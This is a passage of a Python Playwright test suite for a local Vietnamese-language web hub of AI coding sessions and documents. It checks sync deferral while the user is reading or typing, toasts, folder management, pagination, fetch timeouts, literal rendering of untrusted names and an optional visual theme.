    page.wait_for_selector("text=Sync nav kbd", timeout=5000)
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    restored_nav = page.evaluate("document.querySelector('nav').contains(document.activeElement) && document.activeElement.textContent")
    assert restored_nav == nav_proj_text, f"keyboard apply did not restore focus to nav item: {restored_nav!r} vs {nav_proj_text!r}"
    # focus-visible inside main (tab button)
    page.locator("input[type=search]").focus()
    page.keyboard.press("Tab")
    page.keyboard.press("Tab")
    main_focus_ok = page.evaluate("document.querySelector('main').contains(document.activeElement) && document.activeElement.matches(':focus-visible')")
    assert main_focus_ok, "Tab did not focus-visible a main control"
    # a late reply may rebuild a control, so compare what is focused and not the node
    page.evaluate("window.__mainFocus = document.activeElement.outerHTML")
    rename("bbb", "Sync main kbd")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    assert page.locator("text=Sync main kbd").count() == 0, "applied while main control had keyboard focus"
    assert page.evaluate("document.activeElement.outerHTML === window.__mainFocus"), "main keyboard focus dropped"
    page.evaluate("document.activeElement && document.activeElement.blur()")
    page.wait_for_selector("text=Sync main kbd", timeout=5000)
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    # keyboard apply with no prior focused control puts focus on main
    page.locator("main table").hover()
    rename("bbb", "Sync kbd fallback")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    page.mouse.move(5, 5)
    page.locator("#toast button.primary").focus()
    page.keyboard.press("Enter")
    page.wait_for_selector("text=Sync kbd fallback", timeout=5000)
    assert page.evaluate("document.activeElement === document.querySelector('main')"), "keyboard apply did not fall back to main"
    page.evaluate("document.activeElement && document.activeElement.blur()")
    assert not page.evaluate("document.querySelector('main').hasAttribute('tabindex')"), "main kept tabindex after blur"

    # mouse open + Esc leaves :focus-visible on opener but must not block sync
    page.locator(".doc-name").first.click()
    page.wait_for_selector("dialog.viewer[open]")
    page.mouse.move(5, 5)
    page.keyboard.press("Escape")
    page.wait_for_selector("dialog.viewer", state="detached", timeout=5000)
    rename("bbb", "Sync mouse esc")
    page.wait_for_selector("text=Sync mouse esc", timeout=5000)
    assert page.locator("#toast").count() == 0, "mouse open + Esc blocked auto-apply"

    # (5) non-collapsed selection inside main and held pointer button count as reading
    sel_text = page.evaluate("""() => {
        const h1 = document.querySelector('main h1');
        const r = document.createRange();
        r.selectNodeContents(h1);
        const s = window.getSelection();
        s.removeAllRanges();
        s.addRange(r);
        return s.toString();
    }""")
    assert sel_text == "C-CodeX", sel_text
    rename("bbb", "Sync text select")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    assert page.locator("text=Sync text select").count() == 0, "applied while text was selected"
    assert page.evaluate("window.getSelection().toString()") == "C-CodeX", "selection cleared during sync"
    page.evaluate("window.getSelection().removeAllRanges()")
    page.wait_for_selector("text=Sync text select", timeout=5000)
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    h1_box = page.locator("main h1").bounding_box()
    page.mouse.move(h1_box["x"] + h1_box["width"] / 2, h1_box["y"] + h1_box["height"] / 2)
    page.mouse.down()
    rename("bbb", "Sync pointer hold")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    assert page.locator("text=Sync pointer hold").count() == 0, "applied while pointer button was held"
    page.mouse.up()
    page.mouse.move(5, 5)
    page.wait_for_selector("text=Sync pointer hold", timeout=5000)
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    # non-primary button must not set pointerDown, and contextmenu or buttons=0 pointermove clears it
    page.mouse.move(h1_box["x"] + h1_box["width"] / 2, h1_box["y"] + h1_box["height"] / 2)
    page.mouse.down(button="middle")
    assert not page.evaluate("pointerDown"), "non-primary button set pointerDown"
    page.mouse.up(button="middle")
    page.mouse.down(button="left")
    assert page.evaluate("pointerDown"), "primary button did not set pointerDown"
    page.evaluate("document.querySelector('main h1').dispatchEvent(new MouseEvent('contextmenu', {bubbles: true}))")
    assert not page.evaluate("pointerDown"), "contextmenu did not clear pointerDown"
    page.mouse.up(button="left")
    page.mouse.down(button="left")
    page.evaluate("document.querySelector('main h1').dispatchEvent(new PointerEvent('pointermove', {buttons: 1, bubbles: true}))")
    assert page.evaluate("pointerDown"), "pointermove with buttons=1 cleared pointerDown"
    page.evaluate("document.querySelector('main h1').dispatchEvent(new PointerEvent('pointermove', {buttons: 0, bubbles: true}))")
    assert not page.evaluate("pointerDown"), "pointermove with buttons=0 did not clear pointerDown"
    page.mouse.up(button="left")
    page.mouse.move(5, 5)

    # (c) focused search input delays apply and keeps the same node and focus
    page.locator("input[type=search]").focus()
    page.evaluate("window.__searchNode = document.querySelector('input[type=search]')")
    rename("bbb", "Sync search focus")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    assert page.locator("text=Sync search focus").count() == 0, "applied while search was focused"
    same_focus = page.evaluate("document.querySelector('input[type=search]') === window.__searchNode && document.activeElement === window.__searchNode")
    assert same_focus, "search node or focus was lost"
    page.evaluate("document.activeElement.blur()")
    page.wait_for_selector("text=Sync search focus", timeout=5000)
    page.wait_for_selector("#toast", state="detached", timeout=5000)

    # (d) pointer over session table blocks redraw until pointer moves away
    page.locator("main table").hover()
    rename("bbb", "Sync table hover")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    assert page.locator("text=Sync table hover").count() == 0, "redrew while hovering session table"
    wait_polls(1)
    assert page.locator("text=Sync table hover").count() == 0, "applied on later tick while hovering"
    page.mouse.move(5, 5)
    page.wait_for_selector("text=Sync table hover", timeout=5000)
    page.wait_for_selector("#toast", state="detached", timeout=5000)

    # load() after a user change clears pendingData
    page.click("tr.s >> nth=0")
    page.wait_for_selector("tr.d")
    page.mouse.move(5, 5)
    rename("bbb", "Sync before change")
    page.wait_for_selector("#toast:has-text('Có cập nhật mới')", timeout=5000)
    assert page.evaluate("pendingData !== null"), "pendingData not set"
    page.locator("tr.d button.pin[aria-pressed] >> nth=0").click()
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    page.wait_for_selector("text=Sync before change", timeout=5000)
    assert page.evaluate("pendingData === null"), "load() after user change did not clear pendingData"
    page.mouse.move(5, 5)
    page.locator("tr.s >> nth=0").dispatch_event("click")
    page.wait_for_selector("tr.d", state="detached", timeout=5000)

    # (e) viewer open: real toast click, contrast, doc toast precedence + restore, collapse applies with pointer away
    page.click("tr.s >> nth=0")
    page.wait_for_selector("tr.d")
    page.click(".doc-name:has-text('plan.md') >> nth=0")
    page.wait_for_selector("dialog.viewer[open]")
    page.mouse.move(5, 5)
    rename("bbb", "Sync viewer click")
    page.wait_for_selector("dialog.viewer #toast:has-text('Có cập nhật mới')", timeout=5000)
    low = page.evaluate(CONTRAST)
    assert not low, f"low contrast with toast in viewer: {low}"
    page.screenshot(path=f"{out}/sync_viewer_toast.png")
    page.locator("dialog.viewer #toast button:has-text('Cập nhật')").click()
    page.wait_for_selector("#toast", state="detached", timeout=5000)
    page.wait_for_selector("text=Sync viewer click", timeout=5000)
    assert page.locator("dialog.viewer[open]").count() == 1, "viewer closed on toast click"
    # hub toast never replaces a doc toast, and closing doc toast restores hub toast
    page.evaluate("showToast('Tài liệu đã đổi', [{text:'Tải lại', on:function(){}}], 'doc')")
    page.wait_for_selector("dialog.viewer #toast:has-text('Tài liệu đã đổi')", timeout=5000)
    rename("bbb", "Sync viewer open")
    page.wait_for_function("pendingData && pendingData.sessions.some(s => s.title === 'Sync viewer open')", timeout=5000)
    assert page.locator("dialog.viewer #toast:has-text('Tài liệu đã đổi')").count() == 1, "hub toast replaced doc toast"
    page.locator("dialog.viewer #toast button[aria-label='Đóng thông báo']").click()
    page.wait_for_selector("dialog.viewer #toast:has-text('Có cập nhật mới')", timeout=5000)
    # closing dialog with doc toast restores hub toast on body when still reading
    page.evaluate("showToast('Tài liệu đã đổi', [{text:'Tải lại', on:function(){}}], 'doc')")
    page.wait_for_selector("dialog.viewer #toast:has-text('Tài liệu đã đổi')", timeout=5000)
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    wait_polls(1)
    assert page.locator("text=Sync viewer open").count() == 0, "visibilitychange applied while viewer was open"
    page.locator("dialog.viewer button:has-text('Đóng')").click()
    page.wait_for_selector("dialog.viewer", state="detached", timeout=5000)
    page.mouse.move(5, 5)
    wait_polls(2)
    assert page.locator("tr.d").count() == 1, "expanded row closed after viewer close"
    assert page.locator("text=Sync viewer open").count() == 0, "applied while row was still expanded"
    assert page.locator("body > #toast:has-text('Có cập nhật mới')").count() == 1, "hub toast did not return to body after doc toast"
    # move pointer away before collapsing so collapse itself applies immediately
    page.mouse.move(5, 5)
    page.locator("tr.s >> nth=0").dispatch_event("click")
    assert page.locator("text=Sync viewer open").count() >= 1, "collapse itself did not apply pendingData"
    assert page.locator("#toast").count() == 0, "toast remained after collapse apply"

    # Docs tab "Cũ" stays open across an apply
    page.click(".tabs button >> nth=1")
    page.wait_for_selector("button:has-text('Đánh dấu cũ')")
    page.locator("button:has-text('Đánh dấu cũ') >> nth=0").click()
    page.wait_for_selector("details summary")
    page.locator("details summary").click()
    page.wait_for_selector("details[open]")
    page.mouse.move(5, 5)
    page.evaluate("document.activeElement && document.activeElement.blur()")
    rename("bbb", "Sync docs old open")
    page.wait_for_function("DATA.some(s => s.title === 'Sync docs old open')", timeout=5000)
    assert page.locator("details[open]").count() == 1, "Docs tab Cũ closed across apply"
    page.click(".tabs button >> nth=0")
    page.wait_for_selector("tr.s")
    page.mouse.move(5, 5)
    page.evaluate("document.activeElement && document.activeElement.blur()")

    # (f) nav.scrollTop stays preserved across an apply
    store.update(home, lambda x: x["projects"].extend([f"NavProj {i}" for i in range(25)]))
    srv.sync.invalidate()
    page.wait_for_selector("nav button:has-text('NavProj 24')", timeout=5000)
    page.evaluate("document.querySelector('nav').scrollTop = 180")
    nt = page.evaluate("document.querySelector('nav').scrollTop")
    assert nt > 0, f"nav did not scroll: {nt}"
    rename("bbb", "Sync nav scroll")
    page.wait_for_selector("text=Sync nav scroll", timeout=5000)
    assert page.evaluate("document.querySelector('nav').scrollTop") == nt, "nav.scrollTop reset across apply"

    # (g) stale line appears on build error without redrawing search input, then disappears after recovery
    page.evaluate("window.__staleSearch = document.querySelector('input[type=search]')")
    orig_build = build.build_data
    try:
        build.build_data = lambda _home: (_ for _ in ()).throw(RuntimeError("boom"))
        srv.sync.invalidate()
        page.wait_for_selector(".note:has-text('Hub không làm mới được dữ liệu, đang hiện bản cũ.')", timeout=5000)
        assert page.evaluate("document.querySelector('input[type=search]') === window.__staleSearch"), "stale line redrew search input"
    finally:
        build.build_data = orig_build
    srv.sync.invalidate()
    page.wait_for_selector("text=Hub không làm mới được dữ liệu, đang hiện bản cũ.", state="detached", timeout=10000)

    # (h) token change stops polling, shows restart toast in open dialog, and moves it back to body on close
    page.locator(".doc-name").first.click()
    page.wait_for_selector("dialog.viewer[open]")
    orig_token = srv.token
    try:
        srv.token = "new-t0ken"
        page.wait_for_selector("dialog.viewer #toast:has-text('Hub đã khởi động lại')", timeout=5000)
        assert page.locator("dialog.viewer #toast button:has-text('Tải lại trang')").count() == 1, "restart toast missing reload button"
        page.locator("dialog.viewer button:has-text('Đóng')").click()
        page.wait_for_selector("dialog.viewer", state="detached", timeout=5000)
        assert page.locator("body > #toast:has-text('Hub đã khởi động lại')").count() == 1, "restart toast did not move back to body"
        polls_after = []
        page.on("request", lambda r: polls_after.append(r.url) if r.url.endswith("/api/version") else None)
        page.wait_for_timeout(700)
        assert not polls_after, f"polling continued after 403: {polls_after}"
    finally:
        srv.token = orig_token

    assert not (errors or alerts or external), (errors, alerts, external)
    page.close()

    # sync fetch AbortController 10s timeout recovers polling after a hung request
    tpage = browser.new_page(viewport={"width": 1280, "height": 500})
    terrors = []
    tpage.on("pageerror", lambda e: terrors.append(str(e)))
    tpage.clock.install()
    tpage.add_init_script("window.HUB_POLL_MS = 300")
    tpage.goto(url)
    tpage.wait_for_selector("nav button")
    tpage.click("nav button:has-text('C-CodeX')")
    tpage.wait_for_selector("tr.s")
    tpage.mouse.move(5, 5)
    tpage.evaluate("document.activeElement && document.activeElement.blur()")
    tpage.evaluate("""() => {
        const origFetch = window.fetch;
        window.__stalled = 0;
        window.__aborted = 0;
        window.fetch = (u, opts) => {
            if (!window.__stalled && String(u).endsWith('/api/version')) {
                window.__stalled = 1;
                return new Promise((_res, rej) => {
                    if (opts && opts.signal) {
                        opts.signal.addEventListener('abort', () => {
                            window.__aborted++;
                            rej(new DOMException('Aborted', 'AbortError'));
                        });
                    }
                });
            }
            return origFetch(u, opts);
        };
    }""")
    tpage.clock.fast_forward(350)
    tpage.wait_for_function("window.__stalled === 1", timeout=5000)
    tpage.clock.fast_forward(9000)
    assert tpage.evaluate("window.__aborted === 0 && ticking === true"), "sync fetch aborted before 10s"
    tpage.clock.fast_forward(1500)
    tpage.wait_for_function("window.__aborted === 1 && ticking === false", timeout=5000)
    rename("bbb", "Sync after timeout")
    tpage.clock.fast_forward(350)
    tpage.wait_for_selector("text=Sync after timeout", timeout=5000)
    assert not terrors, terrors
    tpage.close()
    print("sync ok")


def check_folders(browser, url, home, out) -> None:
    page = browser.new_page(viewport={"width": 1280, "height": 800})
    # The runner supplies the active server without changing this check's interface
    srv = check_folders.srv
    original = store.load(home)["folders"]
    original_projects = store.load(home)["projects"]
    errors, alerts, requests = [], [], []
    answers = []
    page.on("pageerror", lambda e: errors.append(str(e)))

    def dialog(d):
        if answers:
            answer = answers.pop(0)
            d.dismiss() if answer is None else d.accept(answer)
        else:
            alerts.append(d.message)
            d.dismiss()

    page.on("dialog", dialog)
    page.on("request", lambda r: requests.append(r.post_data_json) if r.method == "POST" and r.url.endswith("/api/folder") else None)

    def folder():
        return page.locator(".folder").first

    def toggle():
        return folder().locator(".folder-toggle")

    def reload():
        page.reload()
        page.wait_for_selector(".ungrouped")

    def replace(value):
        store.update(home, lambda x: x.__setitem__("folders", value))
        srv.sync.invalidate()
        reload()

    try:
        page.goto(url)
        replace([])
        first = page.locator(".proj").first.get_attribute("data-proj")
        names = page.evaluate("projects.slice()")
        page.get_by_role("button", name="+ Thư mục", exact=True).click()
        page.locator("dialog input").fill("Công việc")
        page.locator("dialog input").press("Enter")
        page.wait_for_selector(".folder-toggle:has-text('Công việc')")
        fid = folder().get_attribute("data-folder")
        page.locator(".ungrouped .proj").first.drag_to(folder())
        page.wait_for_selector(".folder .proj")
        assert store.load(home)["folders"][0]["projects"] == [first]
        toggle().click()
        page.wait_for_selector('.folder-toggle[aria-expanded="false"]')
        reload()
        page.wait_for_selector('.folder-toggle[aria-expanded="true"]')
        assert page.evaluate("collapsedFolders().includes(folders[0].id)")
        toggle().click()
        page.wait_for_selector('.folder-toggle[aria-expanded="false"]')
        # A non-current folder stays collapsed across reloads
        if len(names) > 1:
            store.update(home, lambda x: x["folders"][0].__setitem__("projects", [names[1]]))
            srv.sync.invalidate()
            reload()
            page.wait_for_selector('.folder-toggle[aria-expanded="false"]')
            page.evaluate("state.project = projects[1]; render()")
            page.wait_for_selector('.folder-toggle[aria-expanded="true"]')
            assert page.evaluate("collapsedFolders().includes(folders[0].id)")
            toggle().click()
            page.wait_for_selector('.folder-toggle[aria-expanded="false"]')
        page.evaluate("localStorage.setItem('hub.folders.collapsed', 'junk')")
        reload()
        page.wait_for_selector('.folder-toggle[aria-expanded="true"]')
        for raw in ('{}', '[1]', 'null'):
            page.evaluate("v => localStorage.setItem('hub.folders.collapsed', v)", raw)
            assert page.evaluate("collapsedFolders()") == []
        page.evaluate("localStorage.removeItem('hub.folders.collapsed')")

        replace([{"id": fid, "name": "Công việc", "projects": names + ["Missing project"]}])
        assert folder().locator(".proj").count() == len(names)
        assert page.locator(".ungrouped .proj").count() == 0
        assert toggle().locator(".mono").inner_text() == str(page.evaluate("DATA.length"))
        for filters in ({"tool": "Claude"}, {"from": "9999-01-01"}, {"to": "0001-01-01"}):
            page.evaluate("filters => { Object.assign(state, {tool:'', from:'', to:''}, filters); render(); }", filters)
            total = sum(int(n) for n in folder().locator(".proj .n").all_text_contents())
            assert toggle().locator(".mono").inner_text() == str(total)
            assert total < page.evaluate("DATA.length")
        page.evaluate("Object.assign(state, {tool:'', from:'', to:''}); render()")
        # a late count reply re-renders the sidebar, so measure inside the page
        page.wait_for_function("document.querySelector('.ungrouped').getBoundingClientRect().height >= 36")
        folder().locator(".proj").first.drag_to(page.locator(".ungrouped"))
        page.wait_for_selector(".ungrouped .proj")
        assert first not in store.load(home)["folders"][0]["projects"]
        before = len(requests)
        folder().locator(".proj").first.drag_to(folder())
        page.wait_for_function("!dragging")
        assert len(requests) == before

        # Remove the target after dragstart while the rendered target still exists
        transfer = page.evaluate_handle("new DataTransfer()")
        source = page.locator(".ungrouped .proj").first.element_handle()
        source.dispatch_event("dragstart", {"dataTransfer": transfer})
        assert page.evaluate("dragging")
        store.update(home, lambda x: x.__setitem__("folders", []))
        srv.sync.invalidate()
        with page.expect_response(lambda r: r.url.endswith("/api/folder") and r.request.post_data_json.get("op") == "assign") as missing:
            folder().dispatch_event("drop", {"dataTransfer": transfer})
            source.dispatch_event("dragend", {"dataTransfer": transfer})
        assert missing.value.status == 404
        page.wait_for_selector(".folder", state="detached")
        page.wait_for_function("!dragging")
        assert not alerts, alerts

        replace([{"id": fid, "name": "Công việc", "projects": []}])
        page.wait_for_selector(".folder:has-text('Trống')")
        toggle().click()
        page.wait_for_selector('.folder-toggle[aria-expanded="false"]')
        collapsed = page.evaluate("localStorage.getItem('hub.folders.collapsed')")
        moved = page.locator(".ungrouped .proj").first.get_attribute("data-proj")
        move = page.locator(".ungrouped .proj-row").first.get_by_role("button", name="Chuyển vào thư mục")
        move.focus()
        page.keyboard.press("Enter")
        page.wait_for_selector("dialog.folder-dialog[open] select")
        assert page.locator("dialog .sub").inner_text() == moved
        assert page.locator("dialog select").evaluate("e => e === document.activeElement")
        # arrow keys do not change a select in headless Chromium on macOS
        page.locator("dialog select").select_option(fid)
        page.keyboard.press("Tab")
        page.keyboard.press("Enter")
        page.wait_for_selector(".folder .proj")
        page.wait_for_function("p => document.activeElement.dataset.move === p", arg=moved)
        assert toggle().get_attribute("aria-expanded") == "true"
        assert folder().locator(".proj").get_attribute("data-proj") == moved
        assert page.evaluate("localStorage.getItem('hub.folders.collapsed')") == collapsed
        folder().get_by_role("button", name="Tùy chọn thư mục").click()
        assert page.locator("dialog .sub").inner_text() == "Công việc"
        page.get_by_role("button", name="Đổi tên", exact=True).click()
        page.locator("dialog input").fill("X" * 60)
        page.locator("dialog input").press("Enter")
        page.wait_for_selector(".folder-toggle:has-text('" + "X" * 60 + "')")
        assert page.evaluate("document.documentElement.scrollWidth <= innerWidth")
        assert not page.evaluate(CONTRAST)
        page.screenshot(path=f"{out}/folders_desktop.png")
        page.set_viewport_size({"width": 390, "height": 844})
        assert folder().evaluate("e => getComputedStyle(e).display") == "flex"
        toggle().click()
        page.wait_for_selector('.folder-toggle[aria-expanded="false"]')
        toggle().click()
        page.wait_for_selector(".folder .proj")
        assert page.evaluate("document.documentElement.scrollWidth <= innerWidth")
        assert not page.evaluate(CONTRAST)
        assert page.locator("nav button").evaluate_all("bs => bs.every(b => { const r = b.getBoundingClientRect(); return r.width >= 24 && r.height >= 24 })")
        page.screenshot(path=f"{out}/folders_mobile.png")
        for confirm in (False, True):
            folder().get_by_role("button", name="Tùy chọn thư mục").click()
            page.get_by_role("button", name="Xóa thư mục", exact=True).press("Enter")
            if not confirm:
                page.get_by_role("button", name="Hủy", exact=True).click()
                assert folder().count() == 1
            else:
                page.get_by_role("button", name="Xác nhận xóa", exact=True).click()
                page.wait_for_selector(".folder", state="detached")
                page.wait_for_selector(".newfolder:focus")
        assert page.locator(".ungrouped .proj").count() == len(names)

        # Untrusted names are literal text
        store.update(home, lambda x: x["projects"].append(EVIL))
        srv.sync.invalidate()
        replace([{"id": fid, "name": EVIL, "projects": [first]}])
        assert folder().locator(".clip").first.inner_text() == EVIL
        assert page.locator(".ungrouped .proj .clip", has_text=EVIL).count() == 1
        assert not page.locator("nav img").count()
        page.locator(".ungrouped .move-project").first.click()
        page.locator("dialog select").select_option("__new__")
        page.locator("dialog input").fill("Thư mục từ bàn phím")
        page.locator("dialog input").press("Enter")
        page.wait_for_selector(".folder-toggle:has-text('Thư mục từ bàn phím')")
        page.locator(".folder").last.locator(".proj").wait_for()
        assert len(store.load(home)["folders"]) == 2
        assert not (errors or alerts), (errors, alerts)
    finally:
        page.close()
        store.update(home, lambda x: (x.__setitem__("folders", original), x.__setitem__("projects", original_projects)))
        srv.sync.invalidate()
    print("folders ok")


def check_paginated(browser, url, home, srv, out) -> None:
    page = browser.new_page(viewport={"width": 1440, "height": 1000})
    page.add_init_script("window.HUB_POLL_MS = 300")
    requests, errors = [], []
    page.on("request", lambda r: requests.append(r.url.split(url.rstrip("/"))[-1]))
    page.on("pageerror", lambda e: errors.append(str(e)))
    log = home / ".claude/projects/p/aaa.jsonl"
    original_log = log.read_bytes()
    original_store = store.load(home)
    paths = [home / f"Work/CCodex/paginated-{i:03d}.md" for i in range(61)]
    for path in paths:
        path.write_text("# Pagination\n", encoding="utf-8")
    list_files(home, paths)
    store.update(home, lambda st: (st.__setitem__("pins", []), st["doc_state"].__setitem__(str(paths[-1]), "old")))
    srv.sync.invalidate()

    def idle():
        page.mouse.move(5, 5)
        page.evaluate("document.activeElement && document.activeElement.blur()")

    def select_project():
        page.wait_for_selector("nav button")
        page.locator('nav .proj[data-proj="C-CodeX"]').click()
        idle()

    try:
        page.goto(url)
        select_project()
        page.wait_for_function("counts.docs > 0 && counts.links > 0 && views.overview && views.overview.total > 0")
        page.get_by_role("heading", name="Tài liệu mới nhất", exact=True).wait_for()
        assert "/api/data" not in requests
        assert page.evaluate("DATA.every(s => !('files' in s) && !('urls' in s))")
        header = page.locator("header .sub").inner_text()
        page.get_by_role("searchbox").fill("paginated-")
        idle()
        page.wait_for_function("views.overview && views.overview.total === 60 && views.overview.items.length === 20")
        assert page.locator("header .sub").inner_text() == header, "header counts followed the search box"
        page.get_by_role("button", name="Xem tất cả 60 tài liệu", exact=True).click()
        idle()
        page.wait_for_function("views.docs && views.docs.total === 60 && views.docs.items.length === 50")
        page.get_by_role("button", name="Tải thêm", exact=True).click()
        idle()
        page.wait_for_function("views.docs.items.length === 60")
        assert page.evaluate("new Set(views.docs.items.map(f => f.path)).size === 60")
        page.get_by_text("Cũ (1 file)", exact=True).click()
        idle()
        page.wait_for_selector("details .doc-name:text-is('paginated-060.md')")
        page.get_by_label("Hiện cả file nháp").check()
        idle()
        page.wait_for_function("state.showDraft && views.docs && !views.docs.dirty")
        assert any("drafts=1" in path for path in requests)
        page.get_by_text("Cũ (1 file)", exact=True).wait_for()

        # A Docs item supplies its owner without fetching every session
        page.evaluate("sessionCache.clear(); sessionRequests.clear()")
        requests.clear()
        page.get_by_role("button", name="paginated-000.md", exact=True).click()
        page.wait_for_selector("dialog.viewer iframe")
        page.get_by_role("button", name="Danh sách file", exact=True).click()
        page.wait_for_selector('.vdrawer details[data-session="aaa"] button[aria-current="true"]')
        assert sum(path == "/api/session/aaa" for path in requests) == 1, requests
        # A full reload first paints the cached list, then receives fresh detail
        page.locator('.vdrawer button:text-is("paginated-002.md")').focus()
        page.evaluate("""() => {
            const cached = sessionCache.get('aaa');
            cached.files = cached.files.filter(f => !f.path.endsWith('/paginated-001.md'));
            return load();
        }""")
        page.locator('.vdrawer button:text-is("paginated-001.md")').wait_for()
        page.locator('.vdrawer button:focus:text-is("paginated-002.md")').wait_for()
        store.update(home, lambda st: st["renames"].__setitem__("aaa", "Phiên drawer mới"))
        srv.sync.invalidate()
        page.get_by_role("button", name="Cập nhật", exact=True).wait_for()
        page.get_by_role("button", name="Cập nhật", exact=True).click()
        page.locator('.vdrawer details[data-session="aaa"] summary').get_by_text("Phiên drawer mới", exact=True).wait_for()
        page.evaluate("document.querySelector('dialog.viewer').close()")
        page.wait_for_selector("dialog.viewer", state="detached")

        page.get_by_role("searchbox").fill("")
        page.get_by_role("tab", name="Tổng quan", exact=True).click()
        idle()
        page.evaluate("sessionCache.clear(); previousSessions.clear()")
        requests.clear()
        page.locator('tr.s[data-id="aaa"]').click()
        page.wait_for_selector("tr.d .doc-name")
        page.locator('tr.s[data-id="aaa"]').click()
        page.locator('tr.s[data-id="aaa"]').click()
        page.wait_for_selector("tr.d .doc-name")
        assert sum(path == "/api/session/aaa" for path in requests) == 1, requests
        # Keep the composing node through an asynchronous overview reply
        page.locator('tr.s[data-id="aaa"]').hover()
        search = page.get_by_role("searchbox").element_handle()
        search.focus()
        search.dispatch_event("compositionstart")
        page.evaluate("views.overview.dirty = true; requestView('overview', false)")
        page.wait_for_function("!views.overview.busy && !views.overview.dirty")
        assert search.evaluate("e => e === document.activeElement && e === document.querySelector('input[type=search]')")
        assert page.locator("tr.d").count() == 1
        search.dispatch_event("compositionend")
        page.evaluate("state.allDocs = true; render()")
        page.evaluate("path => change('/api/doc-state', {path, state:'old'})", str(paths[1]))
        page.locator("tr.d .doc.old").get_by_role("button", name="paginated-001.md", exact=True).wait_for()
        requests.clear()
        store.update(home, lambda st: st["renames"].__setitem__("aaa", "Đổi phiên phân trang"))
        srv.sync.invalidate()
        idle()
        page.get_by_role("button", name="Cập nhật", exact=True).wait_for()
        assert any(path.startswith("/api/changes?since=") for path in requests), requests
        assert "/api/meta" in requests and "/api/session/aaa" in requests
        assert not any(path.startswith("/api/sessions?") for path in requests), requests
        assert not any(path.startswith("/api/session/") and path != "/api/session/aaa" for path in requests), requests
        page.get_by_role("button", name="Cập nhật", exact=True).click()
        page.locator('tr.s[data-id="aaa"]').get_by_text("Đổi phiên phân trang", exact=True).wait_for()
        page.locator('tr.s[data-id="aaa"]').click()

        # A newly listed path is allowed by the viewer immediately
        new = home / "Work/CCodex/paginated-new.md"
        new.write_text("# New document\n", encoding="utf-8")
        paths.append(new)
        before_version = page.evaluate("dataVersion")
        list_files(home, [new])
        srv.sync.invalidate()
        idle()
        page.wait_for_function("version => dataVersion !== version", arg=before_version)
        page.get_by_role("searchbox").fill("paginated-new")
        page.get_by_role("tab", name="Tài liệu", exact=False).click()
        idle()
        page.get_by_role("button", name="paginated-new.md", exact=True).wait_for()
        with page.expect_response(lambda r: r.url.endswith("/api/view")) as response:
            page.get_by_role("button", name="paginated-new.md", exact=True).click()
        assert response.value.status == 200
        page.evaluate("document.querySelector('dialog.viewer').close()")
        page.wait_for_selector("dialog.viewer", state="detached")
        page.get_by_role("button", name="Đánh dấu cũ", exact=True).click()
        idle()
        page.wait_for_function("views.docs && views.docs.total === 0 && !views.docs.dirty")
        page.get_by_text("Cũ (1 file)", exact=True).wait_for()

        # Hold an older search reply until the latest query has rendered
        held = []
        def delay_query(route):
            if "q=paginated-0&" in route.request.url or route.request.url.endswith("q=paginated-0"):
                held.append(route)
            else:
                route.continue_()
        page.route("**/api/docs?*", delay_query)
        with page.expect_request(lambda r: "q=paginated-0" in r.url):
            page.get_by_role("searchbox").fill("paginated-0")
        page.get_by_role("searchbox").fill("paginated-019")
        page.wait_for_function("views.docs && views.docs.total === 1 && views.docs.items[0].path.endsWith('/paginated-019.md')")
        for route in held:
            with page.expect_response(lambda r: r.url == route.request.url):
                route.continue_()
        page.wait_for_function("views.docs.total === 1 && views.docs.items[0].path.endsWith('/paginated-019.md')")
        assert page.locator("#results .doc-name").all_text_contents() == ["paginated-019.md"]
        assert not errors, errors
        assert "/api/data" not in requests
        page.screenshot(path=f"{out}/paginated.png")
    finally:
        page.close()
        log.write_bytes(original_log)
        store.update(home, lambda st: (st.clear(), st.update(original_store)))
        for path in paths:
            path.unlink(missing_ok=True)
        srv.sync.invalidate()
    print("paginated ok")


def check_look(browser, url, out) -> None:
    """The opt-in Clear look: keyboard switch, survives reload, readable on every screen, and reversible."""
    page = browser.new_page(viewport={"width": 1440, "height": 1000}, reduced_motion="reduce")
    errors = []
    page.on("pageerror", lambda e: errors.append(str(e)))
    look = "() => document.documentElement.getAttribute('data-look')"
    thumb = """() => { const t = document.querySelector('.tabs button[aria-selected=true]'), i = document.querySelector('.tab-indicator');
        return Math.abs(t.getBoundingClientRect().left - i.getBoundingClientRect().left) + Math.abs(t.offsetWidth - i.offsetWidth) }"""

    def readable(label):
        page.mouse.move(1439, 999)
        page.wait_for_timeout(400)
        page.screenshot(path=f"{out}/clear_{label}.png")
        low = page.evaluate(CONTRAST)
        assert not low, (label, low)

    page.goto(url)
    page.wait_for_selector("nav button")
    page.click("nav button:has-text('C-CodeX')")
    page.wait_for_selector("tr.s")
    switch = page.locator(".look-toggle")
    assert switch.get_attribute("aria-checked") == "false"
    switch.focus()
    page.keyboard.press("Space")
    assert page.evaluate(look) == "clear" and switch.get_attribute("aria-checked") == "true"
    assert page.evaluate(thumb) <= 2, "tab indicator was not repositioned after the switch"
    page.reload()
    page.wait_for_selector("nav button")
    assert page.evaluate(look) == "clear", "the look was not remembered"
    page.click("nav button:has-text('C-CodeX')")
    page.wait_for_selector("tr.s")
    readable("overview")
    # state rules must survive the look's own rules (specificity)
    state = page.evaluate("""() => {
        const i = document.querySelector('input[type=search]'), css = () => getComputedStyle(i).boxShadow;
        const radius = getComputedStyle(i).borderTopLeftRadius;
        i.style.transition = 'none';  // read the target value, not the 140ms transition
        i.setAttribute('aria-invalid', 'true'); i.blur(); const rest = css(); i.focus(); const focus = css();
        i.removeAttribute('aria-invalid'); i.blur();
        return {radius, rest, focus} }""")
    assert state["radius"] == "11px", state
    assert "220, 38, 38" in state["rest"] and "220, 38, 38" in state["focus"], state
    page.set_viewport_size({"width": 390, "height": 844})
    page.evaluate("document.querySelector('nav').scrollLeft = 9999")
    assert page.locator(".look-toggle").bounding_box()["x"] >= 0, "switch scrolled out of the project strip"
